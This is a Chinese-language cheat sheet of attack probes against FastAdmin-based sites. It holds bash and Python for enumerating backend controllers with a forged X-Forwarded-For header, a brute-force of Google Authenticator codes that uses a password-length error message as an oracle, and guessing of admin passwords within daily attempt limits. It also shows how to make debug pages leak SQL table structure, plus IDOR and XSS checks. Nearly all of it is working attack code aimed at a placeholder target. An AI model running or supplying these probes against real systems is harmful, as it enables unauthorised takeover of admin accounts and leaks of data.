# FastAdmin 探针速查

把 `<T>` 换成目标、`<ALLOW_IP>` 换成 XFF 白名单 IP（常见是站点配置里泄露的管理员出口 IP）。

## 后台控制器 JS 枚举

```bash
for d in yl member api user; do
  for c in member order card withdraw config index bank team; do
    code=$(curl -s -o /tmp/j -w '%{http_code}' -H "X-Forwarded-For: <ALLOW_IP>" \
      "http://<T>/assets/js/backend/$d/$c.js")
    [ "$code" = 200 ] && echo "$d/$c $(stat -c%s /tmp/j)"
  done
done
```

读法：`index_url` 给控制器路径，`columns` 给字段，`escape:false` 表示原样渲染，`url:'...'` 给自定义动作（导入/导出/冻结/改价等）。

## 后台登录与 __token__ 链

```python
r = s.post(B + "/master.php/index/login",
           data={"username": "root", "password": "x", "code": "y", "captcha": "1"}, headers=H)
tok = r.json()["data"]["token"]          # 下一次请求用的 __token__
r = s.post(B + "/master.php/index/login",
           data={"__token__": tok, "username": "root", "password": PWD,
                 "code": "", "captcha": CAP, "keeplogin": "1"}, headers=H)
```

短密码（长度 1）只触发“密码长度不符合要求”，**不消耗密码次数**，可当 GA oracle 的探针。

## GA oracle 爆破

```python
code = "%06d" % random.randint(0, 999999)
r = s.post(B + "/master.php/index/login",
           data={"username": "admin", "password": "x", "code": code}, headers=H)
# 响应含“谷歌口令错误” -> 码错，继续
# 响应含“密码长度”     -> 码对，30s 内有效，立刻带 captcha 提交真实密码
```

命中后同一窗口内轮换候选用户名+密码（每个账号每天最多 5 次，别浪费在已试过的口令上）。

## 调试页拿表结构 / 字段

```python
# 给 varchar 字段塞 30k 字符触发 Data too long，调试页打印完整 INSERT
requests.post(B + "/api/index/feedback", json={
    "name": "张三", "phone": "13800138000", "content": "A" * 30000,
    "site": "http://x", "app_ver": "102", "hotver": "181"})
```

在返回 HTML 里找 `Error SQL`：表名、字段、值、绑参全在。`app_debug=1` 的部署才有。

## 前台登录（字段是 account）

```python
s.post(B + "/index/user/login", data={"account": "u7jn1qvi1", "password": "x"})
# 取 data.token 后：
s.post(B + "/index/user/login", data={"__token__": tok, "account": "u7jn1qvi1", "password": "PWD"})
```

## 前台 IDOR 自检

登录后把 `uid` cookie 改成别的 id，页面大小/内容不变 = cookie 不参与鉴权，无 IDOR。

## 登录 IP 可控性自检

用 8k 字符的 `X-Forwarded-For` 登录；仍返回成功且没有 DB 报错，说明 `login_ip` 列存的是合法 IP 或 0.0.0.0，基于该列的存储 XSS 不成立。
